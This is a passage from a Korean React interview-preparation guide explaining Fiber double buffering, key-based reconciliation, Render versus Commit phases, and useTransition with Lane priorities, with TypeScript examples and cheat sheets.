   * **`alternate` 상호 참조:** 두 트리의 대응하는 노드는 서로를 `alternate` 프로퍼티로 가리킵니다. 리렌더링이 반복될 때마다 매번 새 `FiberNode` 인스턴스를 힙에 할당하지 않고 `current.alternate` 객체를 재사용해 가비지 컬렉션(GC) 부담을 줄이며, 백그라운드 계산과 DOM 반영이 모두 끝나는 순간 최상위 `FiberRootNode.current` 포인터만 `workInProgress` 트리로 단숨에 교체(Swap)합니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
수천 개 노드를 한 번에 갱신할 때 동기 재귀 모드에서는 16ms 프레임 예산을 초과해 타이핑 지연과 프레임 드랍이 발생하지만, Fiber의 타임 슬라이싱은 작업을 5ms 단위로 잘라 사용자 입력을 먼저 처리합니다. 다만 이 반응성은 공짜가 아니며, (1) 메모리상에 `current`와 `workInProgress` **두 벌의 트리 노드를 유지해야 하는 메모리 오버헤드**와 (2) 백그라운드 작업이 중단·폐기되면서 **렌더링 계산 단계가 여러 번 재실행될 수 있는 실행 모델의 복잡성**을 트레이드오프로 감수합니다.

라이브 코딩이나 자료구조 면접에서 깊은 트리를 콜 스택 오버플로(`Maximum call stack size exceeded`) 없이 순회하거나 중단 가능한 작업기를 작성할 때도 Fiber와 동일한 비재귀 포인터 루프를 그대로 적용할 수 있습니다.

```typescript
// FiberNode의 연결 리스트 포인터 및 Double Buffering 구조
export interface FiberNode {
  tag: number;
  key: string | null;
  type: unknown;
  stateNode: unknown;           // 연결된 실제 브라우저 DOM 노드 참조
  return: FiberNode | null;     // 부모 Fiber (복귀 지점)
  child: FiberNode | null;      // 첫 번째 자식 Fiber
  sibling: FiberNode | null;    // 다음 형제 Fiber
  alternate: FiberNode | null;  // current <-> workInProgress 쌍방향 연결 포인터
}

export interface FiberRootNode {
  containerInfo: HTMLElement;
  current: FiberNode;           // 현재 화면을 대표하는 활성 트리 루트 포인터
}

// current 노드의 alternate를 재사용하여 GC 할당을 최소화하는 Double Buffering 노드 준비기
export function createWorkInProgress(current: FiberNode): FiberNode {
  let wip = current.alternate;
  if (wip === null) {
    wip = {
      tag: current.tag,
      key: current.key,
      type: current.type,
      stateNode: current.stateNode,
      return: null,
      child: null,
      sibling: null,
      alternate: current,
    };
    current.alternate = wip;
  } else {
    // 두 번째 리렌더부터는 기존 alternate 객체를 초기화해 재사용
    wip.type = current.type;
    wip.stateNode = current.stateNode;
    wip.child = null;
    wip.sibling = null;
  }
  return wip;
}

// 콜 스택 재귀 없이 전역 포인터 하나로 중단(Yield)과 재개가 가능한 Fiber WorkLoop
export function createInterruptibleWorkLoop(
  beginWork: (current: FiberNode | null, wip: FiberNode) => FiberNode | null,
  completeWork: (wip: FiberNode) => void,
) {
  let workInProgress: FiberNode | null = null;

  function performUnitOfWork(unitOfWork: FiberNode): FiberNode | null {
    // 1. 하강(beginWork): 자식 비교 후 첫 번째 자식이 있으면 계속 내려감
    const next = beginWork(unitOfWork.alternate, unitOfWork);
    if (next !== null) return next;

    // 2. 상승(completeWork): 리프 도달 시 자신을 완료하고 형제 -> 부모 순으로 이동
    let completedWork: FiberNode | null = unitOfWork;
    while (completedWork !== null) {
      completeWork(completedWork);
      if (completedWork.sibling !== null) {
        return completedWork.sibling;
      }
      completedWork = completedWork.return;
    }
    return null;
  }

  return {
    start(root: FiberRootNode) {
      workInProgress = createWorkInProgress(root.current);
    },
    stepUntilYield(shouldYield: () => boolean): boolean {
      while (workInProgress !== null && !shouldYield()) {
        workInProgress = performUnitOfWork(workInProgress);
      }
      // null이면 전체 트리 계산 완료, 남아 있으면 다음 매크로태스크에서 이어서 실행
      return workInProgress === null;
    },
    commitSwap(root: FiberRootNode, finishedWork: FiberNode) {
      // Double Buffering 완성: 루트 포인터만 새 트리로 원자적 교체
      root.current = finishedWork;
    },
  };
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** React Fiber는 콜 스택 재귀 대신 `child`/`sibling`/`return` 포인터 연결 리스트로 작업을 쪼개 중단·재개하며, `current`와 `workInProgress` 두 트리를 `alternate`로 맞물려 포인터만 교체하는 Double Buffering으로 화면 일관성을 보장합니다.
> * **[선택 기준 / 트레이드오프]** 5ms 타임 슬라이싱으로 16.6ms 프레임 예산과 입력 반응성을 방어하는 대신, 두 트리를 유지하는 메모리 비용과 렌더링 도중 작업 폐기·재실행 가능성을 감수합니다.
> * **[실무·코딩 체크리스트]** `ReactElement`는 매 렌더마다 새로 생성되는 불변 값 객체이고, `FiberNode`는 `alternate`를 통해 재사용되며 상태와 DOM 참조를 영속 보관하는 가변 작업 노드임을 명확히 구분해야 합니다.

---

<a id="reconciliation-heuristics-and-key-index"></a>
### `2.2` O(n) 휴리스틱 Diffing 2원칙과 동적 리스트 `key={index}` 상태 오염

**인과 도입**
직전 절의 `performUnitOfWork` 내부에서 `beginWork`가 호출될 때, React는 현재 화면에 마운트된 `current` 자식 Fiber들과 컴포넌트 함수가 새로 반환한 `ReactElement`들을 대조해 **어느 노드를 재사용하고 어느 노드를 새로 만들지(Reconciliation)** 결정해야 합니다. 그러나 컴퓨터 과학에서 임의의 두 트리를 최소 편집 연산으로 변환하는 일반 알고리즘의 시간 복잡도는 **`O(n^3)`**입니다. 노드가 1,000개만 되어도 10억 번의 비교 연산이 필요해 16.6ms 예산을 아득히 초과하므로, 실무 UI 특성에 맞춘 과감한 제약으로 이를 **`O(n)`**에 끝내야 합니다.

**내부 동작과 불변식**
React는 트리의 다른 층위로 이동한 노드를 추적하지 않고 **오직 같은 부모 아래의 동일 레벨(Level-by-level)**끼리만 비교하며, 다음 두 가지 휴리스틱 가정으로 `O(n)` 선형 비교를 달성합니다.

1. **엘리먼트 `type`이 다르면 서브트리를 전면 폐기한다:**
   같은 위치의 요소가 `<div>`에서 `<section>`으로 바뀌거나 `<LoginForm>`에서 `<ProfileCard>`로 바뀌면, 자식들을 비교하려 들지 않고 기존 `current` Fiber 서브트리와 그 아래의 실제 DOM 노드 및 모든 `useState` 상태를 통째로 언마운트(파괴)한 뒤 새 트리를 처음부터 마운트합니다.
2. **형제 리스트에서는 `key` prop으로 인스턴스 정체성을 식별한다:**
   동일 부모 아래 배열로 렌더링되는 형제 목록에서는 순서가 밀리거나 섞이더라도 개발자가 명시한 `key` 문자열이 같은 `current` Fiber를 찾아 매칭합니다. **`key`와 `type` 두 가지가 모두 일치하면 React는 해당 노드를 새로 만들지 않고 기존 DOM 인스턴스와 Fiber 내부 상태(`useState` 값, DOM 포커스, 스크롤 등)를 그대로 물려준 채 변경된 `props`만 갱신합니다.** (`key`를 생략하면 React는 배열의 위치 인덱스 `0, 1, 2...`를 암묵적 기본 `key`로 사용합니다.)

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
항목이 추가·삭제·정렬되는 동적 리스트에서 배열 인덱스(`key={index}`)를 쓰면 데이터가 아니라 **자리 번호**에 상태가 묶이면서 심각한 상태 오염 버그가 터집니다.

예를 들어 `[A, B]` 목록의 **맨 앞에 새 항목 `C`를 삽입**해 `[C, A, B]`가 된 상황을 추적해 보겠습니다.
* 이전 렌더(`current`): `key=0`은 `A`(내부 `<input>`에 `"메모A"` 입력됨), `key=1`은 `B`입니다.
* 다음 렌더(`workInProgress` with `key={index}`): 새 배열 첫 번째 항목인 `C`가 `key=0`을 배정받습니다.
* React의 판정: "`key=0` 자리에 여전히 똑같은 `Row` 컴포넌트(`type` 동일)가 있구나!"라고 판단하여, **기존 `A`가 쓰던 Fiber 상태(`"메모A"`)와 DOM `<input>`을 새 항목 `C`에 그대로 재사용**하고 `props`만 `C`로 바꿉니다. 정작 맨 마지막 `key=2`가 된 `B`는 이전에 없던 키이므로 새 Fiber로 마운트됩니다.

반대로 이 문제를 피하겠다고 렌더 본문에서 `key={Math.random()}`처럼 매번 바뀌는 난수를 넣으면, 모든 리렌더마다 전체 항목의 `key`가 불일치하여 리스트 전체 DOM과 상태가 매번 파괴·재생성되면서 극심한 성능 저하와 입력창 포커스 증발을 유발합니다.

```tsx
import { useState } from 'react';

export interface TicketItem {
  readonly id: string;   // 서버나 도메인에서 부여된 불변 고유 식별자
  readonly title: string;
}

// 1. 동적 리스트의 정석: 도메인 고유 식별자(item.id)를 key로 지정
export function TicketQueue({ initialTickets }: { initialTickets: readonly TicketItem[] }) {
  const [tickets, setTickets] = useState<readonly TicketItem[]>(initialTickets);
  const [nextSeq, setNextSeq] = useState(1);

  function handlePrependUrgent() {
    const newTicket: TicketItem = {
      id: `ticket-urgent-${nextSeq}`,
      title: `긴급 티켓 #${nextSeq}`,
    };
    setNextSeq(nextSeq + 1);
    // 배열 맨 앞에 삽입하더라도 기존 티켓들의 key(ticket.id)는 변하지 않음
    setTickets([newTicket, ...tickets]);
  }

  return (
    <section>
      <button type="button" onClick={handlePrependUrgent}>맨 위에 긴급 티켓 추가</button>
      <ul>
        {/* 안티패턴: tickets.map((t, index) => <TicketRow key={index} ticket={t} />)
            -> 맨 위에 추가 시 기존 0번 행의 담당자 메모가 새 긴급 티켓 행에 잘못 달라붙음! */}
        {tickets.map((ticket) => (
          <TicketRow key={ticket.id} ticket={ticket} />
        ))}
      </ul>
    </section>
  );
}

function TicketRow({ ticket }: { ticket: TicketItem }) {
  // 이 로컬 상태는 TicketRow의 FiberNode에 귀속됨 (key가 유지되어야 함께 따라감)
  const [assigneeNote, setAssigneeNote] = useState('');

  return (
    <li>
      <span>{ticket.title}</span>
      <input
        type="text"
        value={assigneeNote}
        onChange={(e) => setAssigneeNote(e.target.value)}
        placeholder="담당자 로컬 메모"
      />
    </li>
  );
}

// 2. 역발상 실무 패턴: 단일 컴포넌트에 key를 부여해 props 변경 시 내부 state를 즉시 초기화
export function UserDraftEditor({ selectedUserId }: { selectedUserId: string }) {
  // selectedUserId가 바뀌면 key가 달라져 기존 DraftForm Fiber를 폐기하고 깨끗한 초기 상태로 재마운트함
  return <DraftForm key={selectedUserId} userId={selectedUserId} />;
}

function DraftForm({ userId }: { userId: string }) {
  const [draftText, setDraftText] = useState('');
  return (
    <label>
      대상 ({userId}) 초안:
      <input value={draftText} onChange={(e) => setDraftText(e.target.value)} />
    </label>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** React는 동일 레벨만 비교하고 `type`이 다르면 서브트리를 폐기하며 `key`로 형제를 식별해 `O(n)` Diffing을 달성하므로, 동적 리스트에 `index`를 `key`로 쓰면 삽입·삭제·정렬 시 기존 Fiber 상태와 DOM이 잘못된 항목 데이터에 바인딩됩니다.
> * **[선택 기준 / 트레이드오프]** 순서 변경과 추가·삭제가 절대 없는 정적 목록만 예외적으로 `index`를 허용하고 모든 동적 리스트는 고유 ID(`item.id`)를 써야 하며, 반대로 탭·선택 대상이 바뀔 때 하위 폼 상태를 깨끗이 비우고 싶다면 단일 컴포넌트에 `key={targetId}`를 주어 의도적 리마운트를 유도합니다.
> * **[실무·코딩 체크리스트]** 부모 컴포넌트 함수 **내부**에 자식 컴포넌트 함수를 선언(`function Parent() { function Child() { ... } }`)하면 부모가 리렌더될 때마다 `Child` 함수의 메모리 주소(`type`)가 매번 새로 만들어져 하위 서브트리 전체가 매 렌더마다 강제 언마운트되므로 컴포넌트 선언은 항상 모듈 최상단에 두어야 합니다.

---

<a id="render-phase-flags-vs-commit-phase"></a>
### `2.3` 중단 가능한 순수 Render Phase(`flags` 수집)와 동기 Commit Phase(3단계 DOM 반영)

**인과 도입**
`2.1`에서 Fiber WorkLoop는 5ms마다 실행을 멈추고 브라우저에 제어권을 넘긴다고 했습니다. 그런데 만약 WorkLoop가 트리를 절반쯤 순회하다가 멈춘 상태에서 그때까지 바뀐 내용만 실제 브라우저 DOM에 바로 반영해 버린다면, 사용자는 상단 헤더는 새 데이터인데 하단 본문은 옛날 데이터인 **반쪽짜리 불일치 화면**을 보게 됩니다. 이 문제를 차단하기 위해 React는 전체 렌더링 파이프라인을 **순수 메모리 계산 단계(Render Phase)**와 **원자적 DOM 반영 단계(Commit Phase)** 둘로 엄격히 쪼갭니다.

**내부 동작과 불변식**
두 단계는 메인 스레드 양보 가능 여부와 부수 효과(Side Effect) 허용 여부에서 완전히 대조됩니다.

| 구분 | Render Phase (재조정 계산 단계) | Commit Phase (실제 DOM 반영 단계) |
| :--- | :--- | :--- |
| **실행 방식** | **비동기 분할 가능** — 우선순위 밀림 시 언제든 **중단 · 폐기 · 처음부터 재실행** 가능 | **동기 일괄 실행 (절대 중단 불가)** — 단일 매크로태스크 안에서 끝까지 완료 |
| **다루는 대상** | 오직 메모리 내부의 `workInProgress` Fiber 트리 | 실제 브라우저 호스트 DOM 트리 및 화면 후처리 |
| **내부 세부 흐름** | `beginWork`(Diffing 및 변경 `flags` 비트 표시) → `completeWork`(오프스크린 DOM 노드 생성 및 자식 `subtreeFlags` 합산 버블링) | `before mutation` → `mutation` → `layout` 3단계 순차 실행 |
| **순수성 규칙** | **100% 순수 함수(Pure Function) 필수** — 외부 상태 변이, 네트워크 호출, DOM 직접 수정 금지 | 실제 DOM 삽입/수정/삭제, `ref` 갱신, 예약된 부수 효과(Effect) 실행 허용 |

Render Phase에서 `beginWork`는 실제 DOM을 건드리는 대신 해당 `FiberNode.flags` 필드에 `Placement`(삽입), `Update`(속성 갱신), `Deletion`(삭제) 같은 비트 플래그만 적어 둡니다. 이어서 리프에서 부모로 올라오는 `completeWork`가 자식들의 플래그를 부모의 `subtreeFlags`에 비트 OR(`|`)로 합산해 올려보내므로, 나중에 Commit Phase에서는 `subtreeFlags === 0`인 깨끗한 서브트리는 아예 내려가지 않고 `O(1)`에 건너뛸 수 있습니다.

백그라운드 트리 계산이 끝까지 완료되면 비로소 중단 불가능한 **Commit Phase**에 진입해 다음 3단계를 동기적으로 통과합니다.
1. **`before mutation` 단계:** 실제 DOM이 변경되기 직전 시점의 레이아웃 스냅샷(예: 새 채팅 추가 직전의 스크롤 높이 `getSnapshotBeforeUpdate`)을 읽습니다.
2. **`mutation` 단계:** 수집된 `flags`를 따라 **실제 브라우저 DOM 노드를 삽입·수정·삭제**합니다. (다음 Part 3에서 배울 레이아웃 부수 효과 훅인 `useLayoutEffect`의 이전 클린업도 이 시점에 동기 실행되며, 직후 `root.current = finishedWork`로 트리가 교체됩니다.)
3. **`layout` 단계:** 방금 갱신된 새 DOM 트리가 메모리에 준비된 직후(아직 브라우저가 화면 픽셀을 페인트하기 직전), 새 DOM 크기를 동기 측정해야 하는 후처리(`useLayoutEffect` 콜백 및 DOM 참조 연결)를 마무리합니다. 반면 화면 그리기를 막지 말아야 하는 일반 네트워크 요청이나 로깅 부수 효과(`useEffect`, Part 3에서 상세 해부)는 브라우저 페인트가 끝난 뒤 비동기로 실행되도록 별도 예약됩니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
프론트엔드 초심자가 가장 흔히 범하는 치명적 실수는 **컴포넌트 함수 본문(Render Phase) 안에서 외부 변수를 수정하거나 `fetch()` API 요청을 바로 호출**하는 것입니다. 동시성 렌더링에서 사용자가 키보드를 연속 입력하면 진행 중이던 Render Phase는 커밋되지 못한 채 버려지고 처음부터 다시 호출될 수 있으며, 개발 환경의 `<StrictMode>`는 이러한 순수성 위반 버그를 잡아내기 위해 **의도적으로 컴포넌트 함수를 2번 연속 호출**합니다. 따라서 Render 본문에는 오직 `props`와 `state`로부터 결과를 도출하는 순수 계산만 두고, 서버 통신이나 외부 변이는 사용자 이벤트 핸들러(`onClick`, `onSubmit`)나 Commit 이후의 Effect로 완전히 격리해야 합니다.

```tsx
import { useState } from 'react';

// 안티패턴: Render Phase(컴포넌트 본문)에서 외부 상태 변이 및 부수 효과 직접 수행
let globalRenderSequence = 0;

export function ImpureCheckoutSummary({ unitPrice, quantity }: { unitPrice: number; quantity: number }) {
  // 1. 위험: 동시성 렌더링 중단/재시작이나 <StrictMode>에서 화면 커밋 없이도 숫자가 계속 치솟음!
  globalRenderSequence += 1;

  // 2. 위험: 리렌더가 일어날 때마다 서버로 중복 로그/API 요청이 발사됨!
  // fetch('/api/audit-log', { method: 'POST', body: JSON.stringify({ quantity }) });

  return (
    <div>
      총액: {unitPrice * quantity}원 (왜곡된 호출 카운트: {globalRenderSequence})
    </div>
  );
}

// 정석: Render 본문은 100% 순수 파생 계산만 수행하고, 부수 효과는 이벤트 핸들러로 격리
export function PureCheckoutSummary({
  unitPrice,
  quantity,
  onOrderConfirmed,
}: {
  unitPrice: number;
  quantity: number;
  onOrderConfirmed: (totalAmount: number) => void;
}) {
  const [submitting, setSubmitting] = useState(false);

  // 순수 계산: 같은 props/state 입력에 대해 몇 번이 재호출되어도 항상 동일한 결과 보장
  const subtotal = unitPrice * quantity;
  const shippingFee = subtotal >= 30_000 ? 0 : 3_000;
  const totalAmount = subtotal + shippingFee;

  async function handleConfirmClick() {
    // 이벤트 핸들러는 Render Phase 밖이므로 네트워크 요청 등 부수 효과를 안전하게 수행 가능
    if (submitting) return;
    setSubmitting(true);
    try {
      await fetch('/api/orders', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ quantity, totalAmount }),
      });
      onOrderConfirmed(totalAmount);
    } finally {
      setSubmitting(false);
    }
  }

  return (
    <section>
      <p>결제 예정 금액: {totalAmount.toLocaleString()}원</p>
      <button type="button" disabled={submitting} onClick={handleConfirmClick}>
        {submitting ? '결제 처리 중...' : '결제하기'}
      </button>
    </section>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** Render Phase는 메모리 내 `workInProgress` 트리에서 변경 `flags`만 수집하는 중단·재실행 가능한 순수 계산 단계이고, Commit Phase는 계산된 변경을 `before mutation` → `mutation` → `layout` 3단계로 실제 DOM에 동기 일괄 반영하는 중단 불가능한 단계입니다.
> * **[선택 기준 / 트레이드오프]** 사용자 행동(클릭, 제출)으로 촉발되는 부수 효과는 이벤트 핸들러에 두고, 화면 마운트 자체로 촉발되어야 하는 동기화만 Commit 이후의 Effect(Part 3)로 격리합니다.
> * **[실무·코딩 체크리스트]** 컴포넌트 본문 안에서 배열 원본을 정렬(`props.items.sort()`)하거나 외부 싱글턴 객체를 수정하면 재렌더링 시 예측 불가능한 상태 오염이 발생하므로 항상 읽기 전용 연산만 수행합니다.

---

<a id="usetransition-lanes-and-time-slicing"></a>
### `2.4` `useTransition` 표면 계약과 31비트 `Lane` · `Scheduler` Time Slicing

**인과 도입**
Render Phase를 5ms 단위로 멈출 수 있게 만들었더라도, **어떤 상태 업데이트가 급하고 어떤 업데이트를 뒤로 미뤄도 되는지** 구분하는 우선순위 체계가 없다면 모든 업데이트가 순서대로 처리됩니다. 사용자가 검색 `<input>`에 글자 하나를 칠 때마다 10,000개 행을 다시 필터링하는 무거운 렌더링이 한 덩어리로 묶이면 결국 입력 커서가 멈칫거리게 되므로, 긴급 입력과 비긴급 화면 전환을 분리하는 API와 내부 스케줄러가 필요합니다.

**선행 프리미티브 표면 계약: `useTransition`**
React 18이 이 우선순위 분리를 개발자에게 노출한 기본 Hook이 **`const [isPending, startTransition] = useTransition()`**입니다.
* **`startTransition(callback)`:** 콜백 내부에서 호출하는 `setState`들을 **"비긴급 전환 업데이트(Transition)"**로 표시합니다. React는 이 렌더링을 백그라운드에서 5ms씩 쪼개 진행하다가, 도중에 사용자의 새 키보드 입력이나 클릭이 들어오면 진행 중이던 전환 렌더링을 **즉시 중단·폐기**하고 새 입력부터 먼저 화면에 반영합니다.
* **`isPending` (`boolean`):** 백그라운드 전환 렌더링이 아직 완료되지 않고 진행 중일 때 `true`가 되며, 이를 이용해 화면을 아예 백지화하지 않고도 미세한 로딩 표시(`aria-busy={isPending}` 등)를 줄 수 있습니다.

**내부 동작과 불변식**
이 동작을 뒷받침하는 React 18 내부 엔진이 **31비트 비트마스크 `Lane` 모델**과 **`Scheduler` 타임 슬라이싱**입니다.

1. **단일 숫자 모델의 한계와 31비트 `Lane` 비트마스크:**
   과거 React는 업데이트마다 단일 숫자 마감 시각(`expirationTime`)을 매겼습니다. 그러나 숫자 대소 비교(`time <= cutoff`)만으로는 여러 비동기 업데이트 중 특정 성격의 작업 묶음만 골라 병합하거나 중간 우선순위 하나만 빼내기가 불가능했습니다. React 18은 JS 엔진이 32비트 부호 있는 정수로 가장 빠르게 다루는 **31개의 개별 비트 자리(`Lane`)**로 우선순위 트랙을 나눴습니다.
   * (개념 요약입니다. 아래 비트 값과 이벤트별 우선순위 매핑은 React 버전에 따라 달라지며 실제 소스의 상수와 다릅니다.) 낮은 자리 비트일수록 우선순위가 높습니다: 클릭·키 입력 등 이산 이벤트는 **`SyncLane`(`0b000...0001`)**, 마우스 드래그·스크롤 같은 연속 입력은 **`InputContinuousLane`**, 일반 데이터 응답은 **`DefaultLane`**, `startTransition` 상태 변경은 16개의 **`TransitionLanes`** 비트를 배정받습니다.
   * 비트마스크이므로 두 업데이트의 배칭 병합(`lanesA | lanesB`), 특정 우선순위 포함 검사(`(lanes & SyncLane) !== 0`), 대기 중인 작업 중 최고 우선순위 추출(`lanes & -lanes`, 2의 보수 연산으로 가장 오른쪽 `1` 비트만 분리)이 모두 루프 없는 **`O(1)` 단일 비트 연산**으로 끝납니다.

2. **`Scheduler`의 5ms 양보와 기아(Starvation) 승격 방어:**
   `Scheduler` 패키지는 Part 1(`0.3`)에서 다룬 원리 그대로 `setTimeout`의 4ms 중첩 지연을 피하기 위해 **`MessageChannel` 매크로태스크**로 작업 루프를 예약합니다. 루프를 돌 때마다 `performance.now() >= deadline`(기본 프레임 조각 **5ms**)인지 검사해 `true`이면 `shouldYieldToHost()` 신호를 보내 메인 스레드를 브라우저 페인트와 입력 처리에 양보합니다.
   이때 만약 사용자가 쉬지 않고 타이핑을 이어가면 낮은 우선순위인 `TransitionLane` 작업이 `SyncLane`에 계속 밀려 영원히 화면에 커밋되지 못하는 **기아(Starvation)** 현상이 생길 수 있습니다. React는 이를 막기 위해 각 `Lane`마다 최초 발생 시점 기준의 만료 시각을 함께 기록하며, `markStarvedLanesAsExpired` 검사를 통해 기한을 넘긴 `Lane`을 **강제로 동기(`Sync`) 우선순위로 승격**시켜 반드시 완료되도록 보장합니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
실무와 라이브 코딩에서 제어 `<input value={query} onChange={...} />`를 최적화할 때 가장 치명적인 실수는 **`setQuery(next)` 자체를 `startTransition` 블록 안에 넣어버리는 것**입니다. 입력창의 `value` 갱신이 비긴급으로 밀리면 사용자가 타이핑한 글자가 화면에 늦게 찍히거나 한글 조합(IME)과 커서 위치가 깨집니다. 반드시 **입력창 텍스트 상태(`query`)는 바깥에서 즉시(`SyncLane`) 갱신**하고, 수천 개 항목을 걸러내는 **파생 목록 상태(`filteredItems`)만 `startTransition` 내부에서 갱신**해야 합니다.

```tsx
import { useState, useTransition, type ChangeEvent } from 'react';

// 1. React 내부 31비트 Lane 비트마스크 O(1) 집합 연산 원리
export const NoLanes             = 0b0000_0000;
export const SyncLane            = 0b0000_0001; // 클릭, 키보드 타이핑 (최고 우선순위)
export const InputContinuousLane = 0b0000_0100; // 스크롤, 드래그
export const DefaultLane         = 0b0001_0000; // 일반 네트워크 응답 setState
export const TransitionLane1     = 0b0100_0000; // startTransition 비긴급 전환

export function mergeLanes(a: number, b: number): number {
  return a | b;
}

export function includesSomeLane(set: number, subset: number): boolean {
  return (set & subset) !== 0;
}

export function pickHighestPriorityLane(lanes: number): number {
  // 2의 보수 성질(-lanes === ~lanes + 1)을 이용해 가장 낮은 자리의 1비트(최고 우선순위)만 O(1) 추출
  return lanes & -lanes;
}

// 2. 라이브 코딩 & 실무 표준: Sync 입력 상태와 Transition 대용량 필터링 상태 분리
export interface LogRecord {
  readonly id: string;
  readonly service: string;
  readonly message: string;
}

export function ConcurrentLogExplorer({ logs }: { logs: readonly LogRecord[] }) {
  // 긴급 상태: 제어 <input>의 표시 텍스트를 지연 없이 제어
  const [keyword, setKeyword] = useState('');
  // 비긴급 상태: 수천 개 DOM 행을 다시 계산해야 하는 필터링 결과
  const [visibleLogs, setVisibleLogs] = useState<readonly LogRecord[]>(logs);
  const [isPending, startTransition] = useTransition();

  function handleSearchChange(e: ChangeEvent<HTMLInputElement>) {
    const nextKeyword = e.target.value;

    // [SyncLane] 1순위: 입력창 글자와 커서는 즉시 동기 반영
    setKeyword(nextKeyword);

    // [TransitionLane] 2순위: 5ms 단위로 쪼개 계산하며 추가 타이핑 발생 시 즉시 양보 후 재시작
    startTransition(() => {
      const normalized = nextKeyword.trim().toLowerCase();
      if (!normalized) {
        setVisibleLogs(logs);
        return;
      }
      setVisibleLogs(
        logs.filter(
          (log) =>
            log.service.toLowerCase().includes(normalized) ||
            log.message.toLowerCase().includes(normalized),
        ),
      );
    });
  }

  return (
    <section>
      <label>
        로그 필터:
        <input
          type="search"
          value={keyword}
          onChange={handleSearchChange}
          placeholder="서비스명 또는 메시지 검색"
          aria-busy={isPending}
        />
      </label>

      {/* 전환 중에도 기존 목록을 백지화하지 않고 투명도만 낮춰 시각적 연속성 유지 */}
      <ul style={{ opacity: isPending ? 0.55 : 1 }}>
        {visibleLogs.map((log) => (
          <li key={log.id}>
            <strong>[{log.service}]</strong> {log.message}
          </li>
        ))}
      </ul>
    </section>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** React 18은 31비트 비트마스크 `Lane`으로 업데이트 우선순위 병합과 최고 우선순위 추출을 `O(1)` 비트 연산으로 수행하고, `Scheduler`가 `MessageChannel` 기반 5ms 타임 슬라이스로 메인 스레드를 양보하되 만료 기한이 지난 작업은 동기 우선순위로 승격해 기아 현상을 방지합니다.
> * **[선택 기준 / 트레이드오프]** 순수 클라이언트 CPU 렌더링 비용 때문에 입력이 버벅거릴 때는 인위적인 대기 시간을 강제하지 않는 `startTransition`을 쓰고, 서버로 나가는 HTTP 요청 횟수 자체를 줄여야 할 때는 Debounce(구획 7에서 상세 구현)를 선택합니다.
> * **[실무·코딩 체크리스트]** `startTransition`에 전달하는 콜백 함수 자체는 **동기 함수**여야 하며(`async` 함수 내부의 `await` 이후 상태 변경은 자동 추적 주의 필요), 제어 `<input>`의 `value` 상태는 절대 Transition 안에 넣지 않습니다.

---

### 구획 3 — 10초 치트시트 & 면접 방어선

| 구분 축 | 핵심 동작 메커니즘 | 프로덕션 장애 시나리오 | 실무 방어 패턴 |
| :--- | :--- | :--- | :--- |
| **Fiber 연결 리스트 & Double Buffering** | 각 `FiberNode`가 `child`·`sibling`·`return` 3개 포인터로 연결되어 전역 `workInProgress` 커서 하나로 비재귀 순회를 중단·재개하며, `current`와 `workInProgress`를 `alternate`로 맞물려 완료 시 루트 포인터만 스왑함 | 백그라운드 작업 중단·재시작 시 미완성 계산이 화면에 노출되거나 매 렌더마다 Fiber 객체를 새로 할당하면 UI 찢어짐과 GC 부담이 급증함 | `alternate` 객체 재사용으로 GC 할당을 줄이고, Render 완료 전까지 실제 화면은 `current` 트리를 유지하다 Commit 시점에 `root.current = finishedWork`로 원자적 교체 |
| **O(n) 휴리스틱 Diffing & key 불변식** | 동일 부모·동일 레벨만 비교하되 (1) `type`이 다르면 서브트리를 통째로 폐기·재마운트하고, (2) 형제 배열에서는 `key`와 `type`이 모두 같을 때만 기존 Fiber 상태와 DOM을 재사용해 `O(n^3)`을 `O(n)`으로 단축함 | 동적 리스트에 `key={index}`를 써서 맨 앞에 새 항목 추가 시 기존 0번 행의 `useState`·`<input>` 값이 새 데이터에 달라붙는 상태 오염, 또는 컴포넌트 내부 중첩 선언으로 매 렌더마다 `type` 주소가 바뀌어 전체 언마운트 발생 | 동적 리스트에는 도메인 고유 ID(`item.id`)를 `key`로 지정하고 `Math.random()`·인라인 컴포넌트 선언을 금지하며, 상태 리셋이 목적일 때만 단일 컴포넌트에 `key={targetId}` 활용 |
| **Render Phase vs Commit Phase** | 중단·폐기·재실행 가능한 순수 Render Phase(`beginWork`·`completeWork`)에서 `flags`와 `subtreeFlags` 비트만 수집한 뒤, 중단 불가능한 Commit Phase(`before mutation → mutation → layout`)에서 DOM을 동기 반영함 | 컴포넌트 함수 본문(Render Phase)에서 외부 전역 변수를 변이하거나 `fetch()`를 호출해 동시성 재시작 및 `<StrictMode>` 이중 호출 시 중복 요청과 상태 왜곡 발생 | Render 본문은 `props`·`state` 기반 순수 계산만 남기고, 배열 원본 변이(`sort()`)를 피하며, 네트워크·외부 상태 변경은 이벤트 핸들러나 Commit 이후 Effect로 격리 |
| **useTransition & 31비트 Lane 스케줄러** | 31비트 비트마스크 `Lane`으로 `SyncLane`·`TransitionLanes` 등의 우선순위를 `O(1)` 비트 연산(`\|`, `& -lanes`)으로 병합·추출하고, `Scheduler`가 `MessageChannel` 5ms 예산마다 양보하되 만료된 작업은 동기로 승격해 기아를 막음 | 제어 `<input>`의 `setKeyword`까지 `startTransition` 내부에 넣어 타이핑 반영이 밀리고 한글 IME 조합·커서가 깨짐, 또는 `Transition`이 연속 입력에 계속 밀려 영원히 커밋되지 않음 | 입력창 텍스트 상태(`keyword`)는 바깥에서 `SyncLane`으로 즉시 갱신하고 무거운 파생 목록 필터링만 `startTransition`에 넣으며, 만료 승격(`markStarvedLanesAsExpired`)으로 완료 보장 |

> **면접 꼬리질문 1문장 방어선**
> * **Q. 동적 리스트에서 `key={index}` 대신 `item.id`를 써야 하는 이유는 무엇이며, 반대로 단일 컴포넌트에 `key`를 바꾸는 기법은 언제 쓰나요?**
